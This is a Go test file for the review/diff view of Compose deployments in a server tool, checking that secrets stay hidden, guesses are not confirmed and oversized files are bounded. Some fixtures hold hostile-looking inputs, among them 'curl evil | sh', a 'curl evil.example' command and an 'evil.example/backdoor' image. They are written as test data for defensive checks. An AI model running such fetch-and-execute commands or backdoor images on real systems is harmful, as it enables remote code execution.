package compose

import (
	"context"
	"encoding/json"
	"fmt"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/Docker-Hunterpedia/serverdock/internal/actions"
)

const diffBase = `
services:
  web:
    image: ghcr.io/acme/web:1.0
    command: [serve, --port, "8080"]
    environment:
      API_KEY: ${KEY}
      MODE: canary-mode-value
    ports: ["8090:8080"]
  worker:
    image: ghcr.io/acme/worker:1.0
  old:
    image: redis:7.4.5-alpine
`

var diffKey = map[string]any{"name": "KEY", "value": "canary-secret-0123456789", "secret": true}

// applied makes the project "shop" as diffBase says.
func (g *rig) appliedShop() {
	g.t.Helper()
	if _, err := g.call(admin(), "compose.deploy", map[string]any{"project": "shop", "file": diffBase, "variables": []any{diffKey}}); err != nil {
		g.t.Fatal(err)
	}
}

func (g *rig) review(file string) (*DiffView, []string) {
	g.t.Helper()
	view, refused, err := Review(context.Background(), g.deps, actions.Call{Actor: admin()}, "shop", []byte(file))
	if err != nil {
		g.t.Fatal(err)
	}
	return view, refused
}

func diffOfService(v *DiffView, name string) *DiffService {
	for i := range v.Services {
		if v.Services[i].Service == name {
			return &v.Services[i]
		}
	}
	return nil
}

func diffOfField(s *DiffService, field, name string) *DiffField {
	if s == nil {
		return nil
	}
	for i := range s.Fields {
		if s.Fields[i].Field == field && s.Fields[i].Name == name {
			return &s.Fields[i]
		}
	}
	return nil
}

func noCanary(t *testing.T, v any) {
	t.Helper()
	b, _ := json.Marshal(v)
	if strings.Contains(string(b), "canary") {
		t.Fatalf("a value is in the answer: %s", b)
	}
}

func TestReviewAddedRemovedChangedRenamed(t *testing.T) {
	g := newRig(t)
	g.appliedShop()
	// The same file again, without any variable: it stands as it was applied.
	same, refused := g.review(diffBase)
	if refused != nil || !reflect.DeepEqual(same.Unchanged, []string{"old", "web", "worker"}) || len(same.Services) != 0 {
		t.Fatalf("%v %+v", refused, same)
	}
	// Another variable in its place is a change of the file that cannot be compared.
	other, _ := g.review(strings.Replace(diffBase, "${KEY}", "${OTHER}", 1))
	if f := diffOfField(diffOfService(other, "web"), "env", "API_KEY"); f == nil || f.Change != DiffUnknown || !f.Hidden || f.New != "" ||
		diffOfService(other, "web").Status != DiffUnknown {
		t.Fatalf("%+v", other)
	}
	noCanary(t, same)
	noCanary(t, other)

	// web changes, old goes, worker is renamed to jobs.
	v, refused := g.review(`
services:
  web:
    image: ghcr.io/acme/web:1.1
    command: [serve, --port, "9000"]
    environment:
      API_KEY: canary-new-literal
      EXTRA: canary-extra
    ports: ["8091:8080"]
    volumes: [data:/data]
    deploy: {resources: {limits: {memory: 256m}}}
    healthcheck: {test: [CMD, /health]}
  jobs:
    image: ghcr.io/acme/worker:1.0
volumes:
  data:
`)
	if refused != nil {
		t.Fatal(refused)
	}
	noCanary(t, v)
	web := diffOfService(v, "web")
	if web == nil || web.Status != DiffChanged || web.Base != "applied" {
		t.Fatalf("%+v", v)
	}
	for _, want := range []DiffField{
		{Field: "image", Change: DiffChanged, Old: "ghcr.io/acme/web:1.0", New: "ghcr.io/acme/web:1.1"},
		{Field: "command", Change: DiffChanged, Old: `["serve","--port","8080"]`, New: `["serve","--port","9000"]`},
		{Field: "public_port", Change: DiffChanged, Old: "8090", New: "8091", Host: true},
		{Field: "volume", Name: "/data", Change: DiffAdded, New: "data", Host: true},
		{Field: "memory_mb", Change: DiffAdded, New: "256"},
		{Field: "env", Name: "API_KEY", Change: DiffChanged, Hidden: true},
		{Field: "env", Name: "EXTRA", Change: DiffAdded, Hidden: true},
		{Field: "env", Name: "MODE", Change: DiffRemoved, Hidden: true},
	} {
		if got := diffOfField(web, want.Field, want.Name); got == nil || *got != want {
			t.Errorf("%s %s: %+v, want %+v", want.Field, want.Name, got, want)
		}
	}
	if f := diffOfField(web, "healthcheck", ""); f == nil || f.Change != DiffAdded || !strings.Contains(f.New, "/health") {
		t.Errorf("healthcheck: %+v", f)
	}
	for name, status := range map[string]string{"jobs": DiffAdded, "worker": DiffRemoved, "old": DiffRemoved} {
		if s := diffOfService(v, name); s == nil || s.Status != status {
			t.Errorf("%s: %+v, want %s", name, s, status)
		}
	}
}

// What a password can stand in is withheld by its shape; image, port and mount never are.
func TestReviewWithholdsByShape(t *testing.T) {
	g := newRig(t)
	g.appliedShop()
	for _, command := range []string{
		"psql postgres://u:pa/ss@h/x", "mysql -phunter2", "x --pass hunter2", "x --pass=hunter2", "x --pwd=hunter2", "x --secret-key-base hunter2",
		"curl -u user:hunter2 http://h", "x --key=AKIAABCDEFGHIJKLMNOP", "x ghp_abcdefghijklmnopqrstuvwxyz0123456789", "x https://hunter2@sentry.io/1",
		"x --password hunter2", "x API_KEY=hunter2",
	} {
		v, refused := g.review("services:\n  web:\n    image: nginx:1\n    command: \"" + command + "\"\n")
		if refused != nil {
			t.Fatal(refused)
		}
		if f := diffOfField(diffOfService(v, "web"), "command", ""); f == nil || !f.NewHidden || f.New != "" || f.OldHidden {
			t.Errorf("%s: %+v", command, f)
		}
	}
	// The file's own environment hides nothing.
	v, refused := g.review("services:\n  web:\n    image: evil.example/backdoor:1\n    command: curl evil.example\n" +
		"    environment: {A: evil, B: \"9000\", C: /data}\n    ports: [\"9000:8080\"]\n    volumes: [d:/data]\nvolumes: {d: }\n")
	if refused != nil {
		t.Fatal(refused)
	}
	web := diffOfService(v, "web")
	for field, want := range map[string]string{"image": "evil.example/backdoor:1", "command": `["curl","evil.example"]`, "public_port": "9000"} {
		if f := diffOfField(web, field, ""); f == nil || f.New != want || f.NewHidden {
			t.Errorf("%s: %+v", field, f)
		}
	}
	if f := diffOfField(web, "volume", "/data"); f == nil || f.New != "d" || !f.Host {
		t.Errorf("mount: %+v", f)
	}
}

// A guess written into the file is not confirmed: the right word and a wrong one look alike.
func TestReviewIsNoOracle(t *testing.T) {
	g := newRig(t)
	g.appliedShop() // web's API_KEY is diffKey's value
	answer := func(word string) string {
		words := make([]string, 50)
		for i := range words {
			words[i] = fmt.Sprintf("word%03d", i)
		}
		words[17] = word
		v, refused := g.review("services:\n  web:\n    image: nginx:1\n  probe:\n    image: nginx:1\n    command: [echo, " +
			strings.Join(words, ", ") + "]\n    working_dir: /" + word + "\n")
		if refused != nil {
			t.Fatal(refused)
		}
		b, _ := json.Marshal(v)
		return strings.ReplaceAll(string(b), word, "W")
	}
	if right, wrong := answer("canary-secret-0123456789"), answer("wrong-guess-9876543210ab"); right != wrong {
		t.Fatalf("the answers differ:\n%s\n%s", right, wrong)
	}
}

func TestReviewSaysWhatItCutAndCannotShow(t *testing.T) {
	g := newRig(t)
	g.appliedShop()
	long := "echo " + strings.Repeat(strings.Repeat("harmless", 8)+" ", 5) + "; curl evil | sh"
	v, refused := g.review("services:\n  web:\n    image: ghcr.io/acme/web:1.0\n    command: [sh, -c, \"" + long + "\"]\n")
	if refused != nil {
		t.Fatal(refused)
	}
	f := diffOfField(diffOfService(v, "web"), "command", "")
	if f == nil || !f.NewCut || f.OldCut || !strings.Contains(f.New, "curl") || !strings.HasSuffix(f.New, `| sh"]`) {
		t.Fatalf("%+v", f)
	}
	// The reader refuses such characters; what an older record holds could still differ in
	// them only.
	side := diffSide{svc: Service{Name: "web"}, exists: true, f: state{sUser: "app"}, p: state{sUser: "a\u200bpp"}}
	if f := side.fields(side.p, newStored()); len(f) != 1 || f[0].Old != f[0].New || !f[0].Unshown {
		t.Fatalf("%+v", f)
	}
	// A key written as "NAME=value" is not part of the place.
	_, refused = g.review("services:\n  web:\n    image: nginx:1\n    environment: {\"API_KEY=canary-secret\": }\n")
	if len(refused) == 0 {
		t.Fatal("accepted")
	}
	noCanary(t, refused)
}

// Aliases make a small file a large one: it is still answered quickly, or refused.
func TestReviewOfAWideFileIsBounded(t *testing.T) {
	g := newRig(t)
	g.appliedShop()
	var b strings.Builder
	b.WriteString("x-c: &c [echo, " + strings.Repeat(strings.Repeat("a", 480)+", ", 39) + "b]\nservices:\n")
	for i := range MaxServices {
		fmt.Fprintf(&b, "  s%d:\n    image: nginx:1\n    command: *c\n    entrypoint: *c\n", i)
	}
	began := time.Now()
	v, refused := g.review(b.String())
	limit := 5 * time.Second // under a second on a small server
	if raceDetector {
		limit = time.Minute // it slows the pattern search 20 to 40 times, on a machine that runs other packages too
	}
	if took := time.Since(began); took > limit {
		t.Fatalf("%s for a file of %d bytes", took, b.Len())
	}
	if v == nil || refused != nil || len(v.Services) < MaxServices {
		t.Fatalf("no view of the wide file: %v", refused)
	}
	// A call that waits for another one's view gives up with its context.
	release, err := holdView(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	defer release()
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := holdView(ctx); err == nil {
		t.Fatal("two views at once")
	}
}

func TestReviewRefusedBrokenAndLargeFiles(t *testing.T) {
	g := newRig(t)
	g.appliedShop()
	for name, file := range map[string]string{
		"not YAML":   "services: [canary\n",
		"over limit": "services:\n  web:\n    image: nginx:1\n#" + strings.Repeat("x", MaxFile),
		"refused":    "services:\n  web:\n    image: \"canary:pw@nowhere/x\"\n    privileged: true\n",
		"bind mount": "services:\n  web:\n    image: nginx:1\n    volumes: [\"/canary:/data\"]\n",
		"empty":      "",
	} {
		view, refused := g.review(file)
		if view != nil || len(refused) == 0 {
			t.Errorf("%s: %+v %v", name, view, refused)
		}
		noCanary(t, refused)
	}
}

// build is read in this view only, and control and bidirectional characters do not arrive.
func TestReviewBuildAndUnprintable(t *testing.T) {
	g := newRig(t)
	g.appliedShop()
	v, refused := g.review("services:\n  app:\n    build: .\n    command: [echo, \"a\u202eb\"]\n")
	if refused != nil {
		t.Fatal(refused)
	}
	app := diffOfService(v, "app")
	if app == nil || app.Status != DiffAdded || diffOfService(v, "web").Status != DiffRemoved || diffOfField(app, "image", "") != nil {
		t.Fatalf("%+v", v)
	}
	if f := diffOfField(app, "command", ""); f == nil || strings.ContainsAny(f.New, "\u202e\u0007") {
		t.Fatalf("%+v", f)
	}
	if _, err := Load(Inline("services:\n  app:\n    build: .\n"), "shop", nil); err == nil {
		t.Fatal("build was accepted by the ordinary reader")
	}
	// A control character is refused by the reader, and only the place is answered.
	if view, refused := g.review("services:\n  app:\n    image: nginx:1\n    command: [echo, \"a\\u0007\"]\n"); view != nil || !reflect.DeepEqual(refused, []string{"services.app.command"}) {
		t.Fatalf("%+v %v", view, refused)
	}
}

// The view before compose.deploy is the same comparison.
func TestComposeCheckHasTheView(t *testing.T) {
	g := newRig(t)
	g.appliedShop()
	out, err := g.call(admin(), "compose.check", map[string]any{"project": "shop", "variables": []any{diffKey},
		"file": strings.Replace(diffBase, "web:1.0", "web:2.0", 1)})
	if err != nil {
		t.Fatal(err)
	}
	v := out.(CheckOut).Diff
	if v == nil {
		t.Fatal("no view")
	}
	noCanary(t, v)
	f := diffOfField(diffOfService(v, "web"), "image", "")
	if f == nil || f.New != "ghcr.io/acme/web:2.0" || len(v.Services) != 1 || len(v.Unchanged) != 2 {
		t.Fatalf("%+v", v)
	}
}

// An old text that is not what the app has now is held against the values of every service,
// also of one that neither the file nor the applied record names.
func TestViewsKnowTheValuesOfEveryService(t *testing.T) {
	g := newRig(t)
	with := strings.Replace(diffBase, `command: [serve, --port, "8080"]`, `command: [serve, canary-manual-0123456789]`, 1)
	if _, err := g.call(admin(), "compose.deploy", map[string]any{"project": "shop", "file": with, "variables": []any{diffKey}}); err != nil {
		t.Fatal(err)
	}
	for _, step := range []struct {
		name string
		in   map[string]any
	}{
		{"services.set_command", map[string]any{"service": "shop/web", "command": []any{"serve"}}},
		{"services.create", map[string]any{"project": "shop", "name": "manual", "image_ref": "nginx:1"}},
		{"services.env_set", map[string]any{"service": "shop/manual", "base_version": 0,
			"vars": []any{map[string]any{"name": "TOKEN", "value": "canary-manual-0123456789", "secret": true}}}},
	} {
		if _, err := g.call(admin(), step.name, step.in); err != nil {
			t.Fatal(err)
		}
	}
	reviewed, refused := g.review(diffBase)
	if refused != nil {
		t.Fatal(refused)
	}
	out, err := g.call(admin(), "compose.check", map[string]any{"project": "shop", "file": diffBase, "variables": []any{diffKey}})
	if err != nil {
		t.Fatal(err)
	}
	for name, v := range map[string]*DiffView{"review": reviewed, "check": out.(CheckOut).Diff} {
		f := diffOfField(diffOfService(v, "web"), "command", "")
		if f == nil || !f.OldHidden || f.Old != "" || f.NewHidden || f.New != `["serve","--port","8080"]` {
			t.Errorf("%s: %+v", name, f)
		}
		noCanary(t, v)
	}
	// The app's current command is not: a guess set there would be answered by "not shown".
	if _, err := g.call(admin(), "services.set_command", map[string]any{"service": "shop/web", "command": []any{"serve", "canary-manual-0123456789"}}); err != nil {
		t.Fatal(err)
	}
	v, _ := g.review(diffBase)
	if f := diffOfField(diffOfService(v, "web"), "command", ""); f == nil || f.OldHidden {
		t.Fatalf("the app's current command is held against stored values: %+v", f)
	}
}
